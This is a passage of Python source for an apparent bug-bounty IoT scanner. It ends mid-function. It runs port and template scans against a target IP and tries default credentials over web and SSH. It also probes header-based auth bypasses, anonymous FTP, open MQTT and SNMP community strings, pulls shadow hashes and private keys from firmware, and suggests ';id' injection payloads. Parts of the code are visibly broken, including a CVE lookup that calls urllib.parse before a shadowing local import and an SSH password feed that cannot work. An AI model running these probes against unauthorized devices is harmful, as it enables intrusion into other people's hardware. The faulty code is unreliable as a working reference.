"""
HUNTER — IoT / Hardware Device Platform
Analyses live IoT devices (by IP) or firmware images for bug-bounty
relevant vulnerabilities: exposed services, default credentials, firmware
secrets, protocol weaknesses, and known CVEs.
"""

import json
import os
import re
import tempfile
import urllib.request
from typing import Any

from core.logger import c, log, section
from core.utils import _cmd_exists, _read_file, _run, _run_json, _tmp_write, slugify

# ---------------------------------------------------------------------------
# Severity constants
# ---------------------------------------------------------------------------

CRITICAL = "CRITICAL"
HIGH     = "HIGH"
MEDIUM   = "MEDIUM"
LOW      = "LOW"
INFO     = "INFO"


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _finding(severity: str, category: str, detail: str, location: str = "") -> dict:
    return {
        "severity": severity,
        "category": category,
        "detail":   detail,
        "location": location,
    }


def _is_ip(s: str) -> bool:
    """Return True if s looks like an IPv4 address (optionally with port)."""
    return bool(re.match(r"^\d{1,3}(\.\d{1,3}){3}(:\d+)?$", s.strip()))


# ---------------------------------------------------------------------------
# Default credential pairs to test
# ---------------------------------------------------------------------------

DEFAULT_CREDS: list[tuple[str, str]] = [
    ("admin",  "admin"),
    ("admin",  "password"),
    ("admin",  "1234"),
    ("admin",  "12345"),
    ("admin",  "123456"),
    ("admin",  ""),
    ("root",   "root"),
    ("root",   ""),
    ("root",   "toor"),
    ("user",   "user"),
    ("guest",  "guest"),
    ("support","support"),
    ("admin",  "admin1234"),
    ("ubnt",   "ubnt"),        # Ubiquiti default
    ("pi",     "raspberry"),   # Raspberry Pi default
    ("admin",  "1111"),
]

# ---------------------------------------------------------------------------
# IoT port categories
# ---------------------------------------------------------------------------

HIGH_RISK_PORTS: dict[int, tuple[str, str]] = {
    23:   ("Telnet",   CRITICAL),
    21:   ("FTP",      HIGH),
    1883: ("MQTT",     HIGH),
    5683: ("CoAP",     MEDIUM),
    102:  ("S7comm",   CRITICAL),
    502:  ("Modbus",   CRITICAL),
    4840: ("OPC-UA",   HIGH),
    161:  ("SNMP",     HIGH),
    9100: ("Printer Raw", MEDIUM),
    631:  ("IPP",      MEDIUM),
    554:  ("RTSP",     HIGH),
    8883: ("MQTT-TLS", LOW),
    2323: ("Alt Telnet", CRITICAL),
    8291: ("Winbox",   HIGH),   # MikroTik
    9999: ("ManageEngine / generic mgmt", MEDIUM),
}


# ---------------------------------------------------------------------------
# Main platform class
# ---------------------------------------------------------------------------

class HardwarePlatform:
    """IoT / hardware device vulnerability scanner for bug bounty programmes."""

    PLATFORM = "hardware"

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    def run_recon(self, target: str, opts: dict) -> dict:
        """
        Perform full IoT/hardware recon on *target*.

        *target* is one of:
          - An IPv4 address (live device)
          - A path to a firmware image file

        Returns a recon dict consumed by build_briefing().
        """
        section(f"[0/6] Hardware recon — target type detection ({target})")

        recon: dict[str, Any] = {
            "target":               target,
            "device_type":          "unknown",
            "services":             [],
            "web_findings":         [],
            "firmware_findings":    [],
            "protocol_findings":    [],
            "cves":                 [],
            "auth_bypass_findings": [],
            "ota_findings":         [],
            "wireless_findings":    [],
            "cloud_api_findings":   [],
            "cgi_findings":         [],
            "all_findings":         [],
        }

        # ── [0/6] Target type detection ─────────────────────────────────
        is_live = _is_ip(target)
        ip      = target.split(":")[0] if is_live else None
        recon["device_type"] = "live_device" if is_live else "firmware_image"
        log(f"Target type: {recon['device_type']}", level="ok")

        # ── [1/6] Network service discovery ─────────────────────────────
        section("[1/6] Network service discovery")
        if is_live and ip:
            recon["services"] = self._nmap_scan(ip)
        else:
            log("Not a live target — skipping network scan.", level="info")

        # ── [2/6] Web interface analysis ────────────────────────────────
        section("[2/6] Web interface analysis")
        if is_live and ip:
            recon["web_findings"] = self._analyse_web(ip, recon["services"])
        else:
            log("Not a live target — skipping web interface analysis.", level="info")

        # ── [3/6] Firmware analysis ──────────────────────────────────────
        section("[3/6] Firmware analysis")
        if not is_live and os.path.isfile(target):
            recon["firmware_findings"] = self._analyse_firmware(target)
        elif is_live:
            log("Live target — no firmware file to analyse.", level="info")
        else:
            log(f"Target path not found: {target}", level="error")

        # ── [4/6] Protocol-specific checks ──────────────────────────────
        section("[4/6] Protocol-specific checks")
        if is_live and ip:
            recon["protocol_findings"] = self._protocol_checks(ip, recon["services"])
        else:
            log("Not a live target — skipping protocol checks.", level="info")

        # ── [5/6] CVE lookup ────────────────────────────────────────────
        section("[5/6] CVE lookup")
        vendor, model = self._extract_vendor_model(recon)
        if vendor or model:
            recon["cves"] = self._cve_lookup(vendor, model)
        else:
            log("Could not determine vendor/model — skipping CVE lookup.", level="warn")

        # ── [6/10] Auth bypass techniques ─────────────────────────────────
        section("[6/10] Authentication bypass")
        if is_live and ip:
            recon["auth_bypass_findings"] = self._step6_auth_bypass(ip, recon["services"])
        else:
            recon["auth_bypass_findings"] = []

        # ── [7/10] OTA update security ────────────────────────────────────
        section("[7/10] OTA update security")
        if is_live and ip:
            recon["ota_findings"] = self._step7_ota_security(ip, recon["services"])
        elif not is_live and os.path.isfile(target):
            recon["ota_findings"] = self._step7_ota_firmware(target)
        else:
            recon["ota_findings"] = []

        # ── [8/10] BLE / RF / CoAP analysis ──────────────────────────────
        section("[8/10] BLE / RF / CoAP")
        if is_live and ip:
            recon["wireless_findings"] = self._step8_wireless_protocols(ip, recon["services"])
        else:
            recon["wireless_findings"] = []

        # ── [9/10] Cloud companion API ────────────────────────────────────
        section("[9/10] Cloud companion API")
        recon["cloud_api_findings"] = self._step9_cloud_companion(target, recon)

        # ── [10/10] CGI / Admin panel extended ────────────────────────────
        section("[10/10] CGI / admin panel extended checks")
        if is_live and ip:
            recon["cgi_findings"] = self._step10_cgi_admin(ip, recon["services"])
        else:
            recon["cgi_findings"] = []

        # ── Aggregate ────────────────────────────────────────────────────
        all_findings: list[dict] = []
        for key in ("web_findings", "firmware_findings", "protocol_findings", "cves",
                    "auth_bypass_findings", "ota_findings", "wireless_findings",
                    "cloud_api_findings", "cgi_findings"):
            all_findings.extend(recon.get(key, []))

        # Add service-level findings
        all_findings.extend(self._services_to_findings(recon["services"]))

        # Deduplicate by (category, location)
        seen: set[tuple[str, str]] = set()
        deduped: list[dict] = []
        for f in all_findings:
            key_tuple = (f.get("category", ""), f.get("location", ""))
            if key_tuple not in seen:
                seen.add(key_tuple)
                deduped.append(f)

        sev_order = {CRITICAL: 0, HIGH: 1, MEDIUM: 2, LOW: 3, INFO: 4}
        deduped.sort(key=lambda x: sev_order.get(x.get("severity", INFO), 4))
        recon["all_findings"] = deduped

        log(f"Total unique findings: {len(deduped)}", level="ok")
        return recon

    # ------------------------------------------------------------------
    # Step implementations
    # ------------------------------------------------------------------

    def _nmap_scan(self, ip: str) -> list[dict]:
        """Run nmap and return a list of service dicts."""
        if not _cmd_exists("nmap"):
            log("nmap not found — skipping port scan.", level="warn")
            return []

        out_xml = os.path.join(tempfile.gettempdir(), f"hunter_nmap_{slugify(ip)}.xml")
        cmd = (
            f'nmap -sV -sC -p- --open -T4 '
            f'-oX "{out_xml}" {ip} 2>/dev/null'
        )
        log(f"Running nmap on {ip} (all ports) — this may take a few minutes …")
        _run(cmd, timeout=600)

        services: list[dict] = []

        # Parse XML output for service info
        if os.path.isfile(out_xml):
            raw = _read_file(out_xml)
            # Extract portid, protocol, state, service name, product, version
            port_blocks = re.findall(
                r'<port protocol="([^"]+)" portid="([^"]+)">(.*?)</port>',
                raw,
                re.DOTALL,
            )
            for proto, portid, block in port_blocks:
                state_m  = re.search(r'<state state="([^"]+)"', block)
                state    = state_m.group(1) if state_m else "unknown"
                svc_m    = re.search(r'<service[^>]*name="([^"]*)"[^>]*product="([^"]*)"[^>]*version="([^"]*)"', block)
                if not svc_m:
                    svc_m = re.search(r'<service[^>]*name="([^"]*)"', block)
                    svc_name = svc_m.group(1) if svc_m else "unknown"
                    product = version = ""
                else:
                    svc_name = svc_m.group(1)
                    product  = svc_m.group(2)
                    version  = svc_m.group(3)

                if state != "open":
                    continue

                services.append({
                    "port":     int(portid),
                    "protocol": proto,
                    "service":  svc_name,
                    "product":  product,
                    "version":  version,
                })

        if not services:
            # Fallback: plain text output
            txt_cmd = f'nmap -sV -sC --open -T4 {ip} 2>/dev/null'
            txt_out = _run(txt_cmd, timeout=300)
            for line in txt_out.splitlines():
                m = re.match(r"(\d+)/(\w+)\s+open\s+(\S+)\s*(.*)", line)
                if m:
                    services.append({
                        "port":     int(m.group(1)),
                        "protocol": m.group(2),
                        "service":  m.group(3),
                        "product":  m.group(4).strip(),
                        "version":  "",
                    })

        log(f"nmap: {len(services)} open service(s) found.", level="ok")
        return services

    def _services_to_findings(self, services: list[dict]) -> list[dict]:
        """Convert raw nmap service list to findings for high-risk ports."""
        findings: list[dict] = []
        for svc in services:
            port = svc.get("port", 0)
            if port in HIGH_RISK_PORTS:
                label, sev = HIGH_RISK_PORTS[port]
                findings.append(_finding(
                    sev,
                    f"Exposed Service: {label}",
                    f"Port {port} ({label}) is open — "
                    f"service: {svc.get('product', '')} {svc.get('version', '')}",
                    f"port/{port}",
                ))
        return findings

    # -- [2/6] Web interface analysis ---------------------------------------

    def _analyse_web(self, ip: str, services: list[dict]) -> list[dict]:
        findings: list[dict] = []
        web_ports: list[int] = []

        # Determine web ports from scan
        for svc in services:
            if svc.get("service", "") in ("http", "https", "http-alt", "ssl/http") or \
               svc.get("port") in (80, 443, 8080, 8443, 8000, 8008, 8888, 8181):
                web_ports.append(svc["port"])

        # Default if scan unavailable
        if not web_ports:
            web_ports = [80, 443, 8080, 8443]

        for port in web_ports[:4]:  # cap at 4 ports
            scheme = "https" if port in (443, 8443) else "http"
            base_url = f"{scheme}://{ip}:{port}"

            # httpx probe
            if _cmd_exists("httpx"):
                probe = _run(
                    f'httpx -u "{base_url}" -title -status-code -tech-detect -silent 2>/dev/null',
                    timeout=30,
                )
                if probe:
                    log(f"httpx: {probe}", level="info")

            # Test default credentials via HTTP
            for user, passwd in DEFAULT_CREDS[:8]:
                curl_cmd = (
                    f'curl -s -o /dev/null -w "%{{http_code}}" -k '
                    f'--connect-timeout 5 -m 10 '
                    f'-u "{user}:{passwd}" '
                    f'"{base_url}/"'
                )
                code = _run(curl_cmd, timeout=15).strip()
                if code in ("200", "302", "301") and code != "401":
                    findings.append(_finding(
                        CRITICAL,
                        "Default Credentials — Web UI",
                        f"Authenticated with default credentials {user}:{passwd} "
                        f"at {base_url} (HTTP {code}).",
                        base_url,
                    ))
                    break  # Found one, move on

            # Check for authentication bypass (direct admin page access)
            admin_paths = [
                "/admin", "/admin/", "/setup", "/config",
                "/cgi-bin/admin.cgi", "/management", "/api/v1/config",
            ]
            for path in admin_paths:
                code = _run(
                    f'curl -s -o /dev/null -w "%{{http_code}}" -k '
                    f'--connect-timeout 5 -m 8 "{base_url}{path}"',
                    timeout=12,
                ).strip()
                if code in ("200", "302"):
                    findings.append(_finding(
                        HIGH,
                        "Authentication Bypass — Admin Path",
                        f"Admin path {path} accessible without credentials (HTTP {code}).",
                        f"{base_url}{path}",
                    ))

            # Nuclei scan
            if _cmd_exists("nuclei"):
                log(f"Running nuclei on {base_url} …")
                nuclei_out = _run(
                    f'nuclei -u "{base_url}" -severity critical,high,medium '
                    f'-silent -json -t default-logins -t cves -t exposed-panels 2>/dev/null',
                    timeout=180,
                )
                for line in nuclei_out.splitlines():
                    line = line.strip()
                    if not line:
                        continue
                    try:
                        obj = json.loads(line)
                        sev_str = obj.get("info", {}).get("severity", "info").upper()
                        sev_map = {"CRITICAL": CRITICAL, "HIGH": HIGH,
                                   "MEDIUM": MEDIUM, "LOW": LOW, "INFO": INFO}
                        sev = sev_map.get(sev_str, MEDIUM)
                        name = obj.get("info", {}).get("name", "nuclei finding")
                        matched = obj.get("matched-at", base_url)
                        findings.append(_finding(
                            sev, f"Nuclei:{name}",
                            obj.get("info", {}).get("description", "")[:300],
                            matched,
                        ))
                    except json.JSONDecodeError:
                        continue

            # ffuf directory discovery
            if _cmd_exists("ffuf"):
                wordlist = "/usr/share/wordlists/dirb/common.txt"
                if os.path.isfile(wordlist):
                    ffuf_out = _run(
                        f'ffuf -u "{base_url}/FUZZ" -w "{wordlist}" '
                        f'-mc 200,204,301,302,403 -s -json 2>/dev/null',
                        timeout=120,
                    )
                    try:
                        ffuf_data = json.loads(ffuf_out)
                        for result in ffuf_data.get("results", [])[:10]:
                            url = result.get("url", "")
                            findings.append(_finding(
                                LOW,
                                "Directory Discovered",
                                f"ffuf found accessible path: {url}",
                                url,
                            ))
                    except json.JSONDecodeError:
                        pass

            # CSRF check — look for forms without CSRF tokens
            page_src = _run(
                f'curl -s -k --connect-timeout 5 -m 10 "{base_url}/"',
                timeout=15,
            )
            if "<form" in page_src.lower() and not re.search(
                r'csrf|_token|nonce', page_src, re.IGNORECASE
            ):
                findings.append(_finding(
                    MEDIUM,
                    "CSRF — Missing Token",
                    "HTML form found on admin page without visible CSRF token.",
                    base_url,
                ))

        log(f"Web interface: {len(findings)} finding(s).", level="ok")
        return findings

    # -- [3/6] Firmware analysis --------------------------------------------

    def _analyse_firmware(self, firmware_path: str) -> list[dict]:
        findings: list[dict] = []

        # Detect format
        file_out = _run(f'file "{firmware_path}" 2>/dev/null') if _cmd_exists("file") else ""
        log(f"File type: {file_out}", level="info")

        # binwalk extraction
        if not _cmd_exists("binwalk"):
            log("binwalk not found — firmware extraction skipped.", level="warn")
            findings.append(_finding(
                INFO,
                "Tool Missing: binwalk",
                "Install binwalk for firmware extraction and filesystem analysis.",
                firmware_path,
            ))
            # Attempt basic strings scan
            return findings + self._firmware_strings_scan(firmware_path)

        out_dir = os.path.join(
            tempfile.gettempdir(),
            f"hunter_fw_{slugify(firmware_path)}",
        )
        os.makedirs(out_dir, exist_ok=True)

        log(f"Extracting firmware with binwalk to {out_dir} …")
        _run(f'binwalk -e "{firmware_path}" -C "{out_dir}" 2>/dev/null', timeout=300)

        # Find the deepest filesystem-like directory
        fs_root = self._find_fs_root(out_dir)
        if not fs_root:
            log("No filesystem extracted from firmware.", level="warn")
            findings += self._firmware_strings_scan(firmware_path)
            return findings

        log(f"Filesystem root: {fs_root}", level="ok")
        findings += self._scan_extracted_fs(fs_root, firmware_path)
        return findings

    def _firmware_strings_scan(self, firmware_path: str) -> list[dict]:
        """Fallback: extract strings from firmware blob and scan for secrets."""
        findings: list[dict] = []
        if not _cmd_exists("strings"):
            return findings

        strings_raw = _run(f'strings "{firmware_path}" 2>/dev/null', timeout=60)
        secret_patterns = [
            (r"password\s*=\s*\S+",          HIGH,   "Hardcoded Password"),
            (r"root:[^:]*:[^:]*:[^:]*:",      CRITICAL, "Passwd Entry (possible hardcoded root)"),
            (r"-----BEGIN[A-Z ]*PRIVATE KEY", CRITICAL, "Private Key"),
            (r"AKIA[0-9A-Z]{16}",             CRITICAL, "AWS Access Key"),
            (r"adminpassword|admin_pass",      HIGH,   "Admin Password String"),
        ]
        for pattern, sev, label in secret_patterns:
            matches = re.findall(pattern, strings_raw, re.IGNORECASE)
            for m in matches[:5]:
                findings.append(_finding(
                    sev, f"Firmware Strings: {label}",
                    f"Found in firmware blob strings: {str(m)[:120]}",
                    firmware_path,
                ))
        return findings

    def _find_fs_root(self, extracted_dir: str) -> str:
        """Find the most likely filesystem root in the extracted binwalk output."""
        # binwalk creates a directory like _firmware.extracted/ with squashfs-root, etc.
        for root, dirs, _files in os.walk(extracted_dir):
            for d in dirs:
                if d.lower() in ("squashfs-root", "rootfs", "fs", "filesystem"):
                    return os.path.join(root, d)
            # Heuristic: directory containing /etc and /bin is the FS root
            if ("etc" in dirs or "bin" in dirs) and ("proc" in dirs or "var" in dirs or "lib" in dirs):
                return root
        return ""

    def _scan_extracted_fs(self, fs_root: str, firmware_path: str) -> list[dict]:
        findings: list[dict] = []

        # /etc/passwd — hardcoded credentials / root with no password
        passwd_path = os.path.join(fs_root, "etc", "passwd")
        if os.path.isfile(passwd_path):
            passwd_content = _read_file(passwd_path)
            for line in passwd_content.splitlines():
                parts = line.split(":")
                if len(parts) >= 2:
                    username = parts[0]
                    pw_field = parts[1]
                    if pw_field not in ("x", "*", "!") and username in ("root", "admin"):
                        findings.append(_finding(
                            CRITICAL,
                            "Hardcoded Root Credentials",
                            f"User '{username}' has a non-shadowed password field in /etc/passwd: "
                            f"{pw_field[:40]} — crack with john/hashcat.",
                            "/etc/passwd",
                        ))

        # /etc/shadow — check for weak hashes
        shadow_path = os.path.join(fs_root, "etc", "shadow")
        if os.path.isfile(shadow_path):
            shadow_content = _read_file(shadow_path)
            for line in shadow_content.splitlines():
                parts = line.split(":")
                if len(parts) >= 2 and parts[1] not in ("*", "!", ""):
                    findings.append(_finding(
                        CRITICAL,
                        "Password Hash in /etc/shadow",
                        f"User '{parts[0]}' has a crackable password hash — "
                        f"attempt offline cracking with hashcat.",
                        "/etc/shadow",
                    ))

        # Private keys
        for root, _dirs, files in os.walk(fs_root):
            for fname in files:
                fpath = os.path.join(root, fname)
                rel   = os.path.relpath(fpath, fs_root)

                # Private key files
                if re.search(r"\.(pem|key|p12|pfx)$", fname, re.IGNORECASE) or \
                   fname in ("id_rsa", "id_dsa", "id_ecdsa", "id_ed25519"):
                    content = _read_file(fpath)
                    if "PRIVATE KEY" in content:
                        findings.append(_finding(
                            CRITICAL,
                            "Private Key in Firmware",
                            f"Private key file found: {rel}",
                            rel,
                        ))

                # SSL certificates (check if self-signed / expired heuristic)
                if fname.endswith(".crt") or fname.endswith(".cer"):
                    findings.append(_finding(
                        MEDIUM,
                        "Bundled SSL Certificate",
                        f"SSL certificate bundled in firmware: {rel} — "
                        "verify it is not the same key used on all devices.",
                        rel,
                    ))

        # Init scripts for insecure service startup
        init_dir = os.path.join(fs_root, "etc", "init.d")
        if os.path.isdir(init_dir):
            for script in os.listdir(init_dir):
                script_path = os.path.join(init_dir, script)
                content = _read_file(script_path)
                if re.search(r"telnetd|ftpd", content, re.IGNORECASE):
                    findings.append(_finding(
                        CRITICAL if "telnetd" in content.lower() else HIGH,
                        "Init Script: Insecure Service",
                        f"Init script '{script}' starts {'telnetd' if 'telnetd' in content.lower() else 'ftpd'} — "
                        "unauthenticated shell access risk.",
                        f"/etc/init.d/{script}",
                    ))
                if re.search(r'passwd\s*=\s*["\']?\w+["\']?', content):
                    findings.append(_finding(
                        HIGH,
                        "Init Script: Hardcoded Password",
                        f"Init script '{script}' contains a hardcoded password.",
                        f"/etc/init.d/{script}",
                    ))

        # CGI scripts — command injection
        cgi_dirs = []
        for root, dirs, files in os.walk(fs_root):
            if "cgi-bin" in root or "cgi_bin" in root:
                for fname in files:
                    cgi_dirs.append(os.path.join(root, fname))

        for cgi_path in cgi_dirs[:20]:
            content = _read_file(cgi_path)
            if re.search(r"system\s*\(|popen\s*\(|exec\s*\(", content):
                rel = os.path.relpath(cgi_path, fs_root)
                findings.append(_finding(
                    HIGH,
                    "CGI: Command Injection Risk",
                    f"CGI script uses system()/popen()/exec() — test with ;id, &&id payloads.",
                    rel,
                ))

        # OS version / software versions
        os_release_path = os.path.join(fs_root, "etc", "os-release")
        if os.path.isfile(os_release_path):
            os_release = _read_file(os_release_path)
            findings.append(_finding(
                INFO,
                "Firmware OS Version",
                f"OS: {os_release[:200]}",
                "/etc/os-release",
            ))

        # BusyBox version
        busybox_out = _run(
            f'find "{fs_root}" -name "busybox" -exec {{}} --help 2>&1 \\; | head -3',
            timeout=20,
        )
        if busybox_out:
            m = re.search(r"BusyBox v?([\d.]+)", busybox_out)
            if m:
                findings.append(_finding(
                    INFO,
                    "BusyBox Version",
                    f"BusyBox version: {m.group(1)} — check for known CVEs.",
                    "busybox",
                ))

        log(f"Firmware analysis: {len(findings)} finding(s).", level="ok")
        return findings

    # -- [4/6] Protocol-specific checks -------------------------------------

    def _protocol_checks(self, ip: str, services: list[dict]) -> list[dict]:
        findings: list[dict] = []
        open_ports = {svc["port"] for svc in services}

        # Telnet — always critical
        if 23 in open_ports or 2323 in open_ports:
            port = 23 if 23 in open_ports else 2323
            findings.append(_finding(
                CRITICAL,
                "Telnet Exposed",
                f"Telnet (port {port}) is open — plaintext credentials transmitted over the network. "
                "Test default credentials immediately.",
                f"{ip}:{port}",
            ))

        # MQTT — test unauthenticated subscribe
        if 1883 in open_ports:
            if _cmd_exists("mosquitto_sub"):
                log("Testing MQTT for unauthenticated access …")
                mqtt_out = _run(
                    f'mosquitto_sub -h {ip} -t "#" -C 1 --timeout 5 2>&1',
                    timeout=15,
                )
                if mqtt_out and "error" not in mqtt_out.lower() and "connect" not in mqtt_out.lower():
                    findings.append(_finding(
                        HIGH,
                        "MQTT: Unauthenticated Subscribe",
                        f"Subscribed to MQTT topic '#' without credentials. "
                        f"Sample message: {mqtt_out[:200]}",
                        f"{ip}:1883",
                    ))
                else:
                    findings.append(_finding(
                        INFO,
                        "MQTT: Authentication Required",
                        "MQTT broker appears to require authentication.",
                        f"{ip}:1883",
                    ))
            else:
                # curl-based probe
                findings.append(_finding(
                    HIGH,
                    "MQTT Port Open",
                    "Port 1883 (MQTT) is open — install mosquitto_sub to test auth.",
                    f"{ip}:1883",
                ))

        # RTSP — test unauthenticated stream access
        if 554 in open_ports:
            rtsp_out = _run(
                f'curl -v --max-time 8 "rtsp://{ip}/" 2>&1',
                timeout=12,
            )
            if "200 OK" in rtsp_out or "RTSP" in rtsp_out:
                findings.append(_finding(
                    HIGH,
                    "RTSP: Unauthenticated Stream",
                    f"RTSP stream accessible without authentication at rtsp://{ip}/",
                    f"{ip}:554",
                ))
            else:
                log("RTSP: no unauthenticated access detected.", level="info")

        # SNMP — test community strings
        if 161 in open_ports:
            if _cmd_exists("onesixtyone"):
                log("Testing SNMP community strings …")
                community_file = _tmp_write("", ["public", "private", "community",
                                                   "snmp", "cisco", "admin", "default"])
                snmp_out = _run(
                    f'onesixtyone -c "{community_file}" {ip} 2>/dev/null',
                    timeout=30,
                )
                if snmp_out and ip in snmp_out:
                    findings.append(_finding(
                        HIGH,
                        "SNMP: Default Community String",
                        f"SNMP responded to default community string: {snmp_out[:200]}",
                        f"{ip}:161",
                    ))
            else:
                findings.append(_finding(
                    HIGH,
                    "SNMP Port Open",
                    "Port 161 (SNMP) is open — install onesixtyone to test community strings.",
                    f"{ip}:161",
                ))

        # UPnP — check for description XML
        upnp_ports = [1900, 5000, 49152, 49153]
        for upnp_port in upnp_ports:
            upnp_out = _run(
                f'curl -s -k --connect-timeout 3 -m 6 "http://{ip}:{upnp_port}/" 2>/dev/null',
                timeout=10,
            )
            if "<?xml" in upnp_out or "<device>" in upnp_out:
                model  = ""
                m = re.search(r"<modelName>([^<]+)</modelName>", upnp_out)
                if m:
                    model = m.group(1)
                findings.append(_finding(
                    MEDIUM,
                    "UPnP Exposed",
                    f"UPnP description XML found at http://{ip}:{upnp_port}/ "
                    f"(model: {model}). "
                    "Use upnp-inspector or miranda to enumerate actions.",
                    f"{ip}:{upnp_port}",
                ))
                break

        # ICS / SCADA specific
        if 502 in open_ports:
            findings.append(_finding(
                CRITICAL,
                "ICS: Modbus Exposed",
                f"Modbus (port 502) open on {ip} — unauthenticated read/write of "
                "coils and registers. Use modbuspal or Metasploit auxiliary/scanner/scada/modbusdetect.",
                f"{ip}:502",
            ))
        if 102 in open_ports:
            findings.append(_finding(
                CRITICAL,
                "ICS: S7comm Exposed",
                f"Siemens S7comm (port 102) open on {ip} — PLCs may be read/written without auth.",
                f"{ip}:102",
            ))

        log(f"Protocol checks: {len(findings)} finding(s).", level="ok")
        return findings

    # -- [5/6] CVE lookup ---------------------------------------------------

    def _extract_vendor_model(self, recon: dict) -> tuple[str, str]:
        """Best-effort extraction of vendor and model from web headers or firmware."""
        vendor = ""
        model  = ""

        # Scan web findings for server header / title clues
        for finding in recon.get("web_findings", []):
            detail = finding.get("detail", "")
            m = re.search(r"(?:Server|Via|X-Powered-By):\s*([^\r\n,]+)", detail)
            if m:
                vendor = m.group(1).split("/")[0].strip()
                break

        # Scan firmware findings for OS release info
        for finding in recon.get("firmware_findings", []):
            if "OS:" in finding.get("detail", ""):
                info = finding["detail"]
                vm = re.search(r'NAME="([^"]+)"', info)
                if vm:
                    vendor = vm.group(1)
                pm = re.search(r'MODEL="([^"]+)"', info)
                if pm:
                    model = pm.group(1)
                break

        return vendor.strip(), model.strip()

    def _cve_lookup(self, vendor: str, model: str) -> list[dict]:
        findings: list[dict] = []
        keyword = f"{vendor} {model}".strip()
        if not keyword:
            return findings

        url = (
            "https://services.nvd.nist.gov/rest/json/cves/2.0"
            f"?keywordSearch={urllib.parse.quote(keyword)}"
            f"&resultsPerPage=10"
        )
        log(f"Querying NVD CVE database for: {keyword!r} …")

        import urllib.parse

        try:
            req = urllib.request.Request(
                url,
                headers={"User-Agent": "HUNTER/1.0 (Bug Bounty Tool)"},
            )
            with urllib.request.urlopen(req, timeout=20) as resp:  # noqa: S310
                data = json.loads(resp.read().decode())
        except Exception as exc:
            log(f"CVE lookup failed: {exc}", level="warn")
            return findings

        vulnerabilities = data.get("vulnerabilities", [])
        for item in vulnerabilities[:10]:
            cve = item.get("cve", {})
            cve_id = cve.get("id", "")
            descriptions = cve.get("descriptions", [])
            desc = next(
                (d["value"] for d in descriptions if d.get("lang") == "en"),
                "",
            )
            metrics = cve.get("metrics", {})
            cvss_v3 = metrics.get("cvssMetricV31", metrics.get("cvssMetricV30", []))
            score = 0.0
            if cvss_v3:
                score = cvss_v3[0].get("cvssData", {}).get("baseScore", 0.0)

            if score >= 9.0:
                sev = CRITICAL
            elif score >= 7.0:
                sev = HIGH
            elif score >= 4.0:
                sev = MEDIUM
            elif score > 0:
                sev = LOW
            else:
                sev = INFO

            findings.append(_finding(
                sev,
                f"CVE: {cve_id}",
                f"CVSS {score}: {desc[:300]}",
                keyword,
            ))

        log(f"CVE lookup: {len(findings)} CVE(s) found.", level="ok")
        return findings

    # -- [6/10] Auth bypass techniques --------------------------------------

    def _step6_auth_bypass(self, ip: str, services: list[dict]) -> list[dict]:
        findings: list[dict] = []
        open_ports = {svc["port"] for svc in services}

        web_ports = [p for p in open_ports if p in (80, 443, 8080, 8443, 8888, 8000, 8081)]

        bypass_paths = [
            "/admin", "/manager", "/config", "/setup", "/maintenance",
            "/debug", "/console", "/shell", "/backdoor", "/test",
            "/firmware", "/update", "/cgi-bin/", "/api/admin",
        ]

        # HTTP auth bypass: direct path access, header tricks
        auth_bypass_headers = [
            {},
            {"X-Original-URL": "/admin"},
            {"X-Rewrite-URL": "/admin"},
            {"X-Custom-IP-Authorization": "127.0.0.1"},
            {"X-Forwarded-For": "127.0.0.1"},
            {"X-Remote-IP": "127.0.0.1"},
            {"X-Client-IP": "127.0.0.1"},
        ]

        for port in web_ports:
            scheme = "https" if port in (443, 8443) else "http"
            base   = f"{scheme}://{ip}:{port}"

            for path in bypass_paths:
                # Direct access (no auth)
                resp = _run(
                    f"curl -sk -o /dev/null -w '%{{http_code}}' --max-time 6 '{base}{path}' 2>/dev/null",
                    timeout=10,
                )
                code = resp.strip().rstrip("'")
                if code in ("200", "301", "302"):
                    findings.append(_finding(
                        HIGH,
                        "Admin Panel Exposed",
                        f"Path {path} returns {code} without credentials at {base}{path}",
                        f"{base}{path}",
                    ))

                # Header-based bypass
                for hdrs in auth_bypass_headers[1:]:
                    hdr_str = " ".join(f"-H '{k}: {v}'" for k, v in hdrs.items())
                    resp2 = _run(
                        f"curl -sk {hdr_str} -o /dev/null -w '%{{http_code}}' --max-time 6 '{base}{path}' 2>/dev/null",
                        timeout=10,
                    )
                    code2 = resp2.strip().rstrip("'")
                    if code2 == "200":
                        hdr_name = list(hdrs.keys())[0]
                        findings.append(_finding(
                            CRITICAL,
                            "Auth Bypass via Header",
                            f"Path {path} accessible with {hdr_name} header — authentication bypass",
                            f"{base}{path}",
                        ))
                        break

        # SSH brute-force indicator (check for weak/default creds)
        if 22 in open_ports:
            for user, pwd in DEFAULT_CREDS[:8]:
                ssh_out = _run(
                    f'ssh -o StrictHostKeyChecking=no -o ConnectTimeout=4 '
                    f'-o PasswordAuthentication=yes -o BatchMode=no '
                    f'{user}@{ip} echo OK 2>&1 <<< "{pwd}"',
                    timeout=10,
                )
                if "OK" in ssh_out or "Permission denied" not in ssh_out and "Connection" not in ssh_out:
                    findings.append(_finding(
                        CRITICAL,
                        "SSH Default Credentials",
                        f"SSH login succeeded with {user}:{pwd}",
                        f"{ip}:22",
                    ))
                    break

        # FTP anonymous login
        if 21 in open_ports:
            ftp_out = _run(
                f'curl -sk --max-time 8 "ftp://anonymous:anonymous@{ip}/" 2>&1',
                timeout=12,
            )
            if "Directory" in ftp_out or "drwxr" in ftp_out or "ftp>" in ftp_out.lower():
                findings.append(_finding(
                    HIGH,
                    "FTP Anonymous Login",
                    "FTP server allows anonymous login — enumerate accessible files",
                    f"{ip}:21",
                ))

        log(f"Auth bypass: {len(findings)} finding(s).", level="ok")
        return findings

    # -- [7/10] OTA update security -----------------------------------------

    def _step7_ota_security(self, ip: str, services: list[dict]) -> list[dict]:
        findings: list[dict] = []
        open_ports = {svc["port"] for svc in services}
        web_ports  = [p for p in open_ports if p in (80, 443, 8080, 8443, 8000, 8888)]

        ota_paths = [
            "/update", "/upgrade", "/firmware", "/ota", "/flash",
            "/cgi-bin/update.cgi", "/cgi-bin/upgrade.cgi",
            "/api/v1/firmware", "/api/firmware/upgrade",
            "/admin/update", "/system/firmware",
        ]

        for port in web_ports:
            scheme = "https" if port in (443, 8443) else "http"
            base   = f"{scheme}://{ip}:{port}"
            for path in ota_paths:
                resp = _run(
                    f"curl -sk -o /dev/null -w '%{{http_code}}' --max-time 6 '{base}{path}' 2>/dev/null",
                    timeout=10,
                )
                code = resp.strip().rstrip("'")
                if code in ("200", "301", "302", "403"):
                    findings.append(_finding(
                        HIGH if code != "403" else MEDIUM,
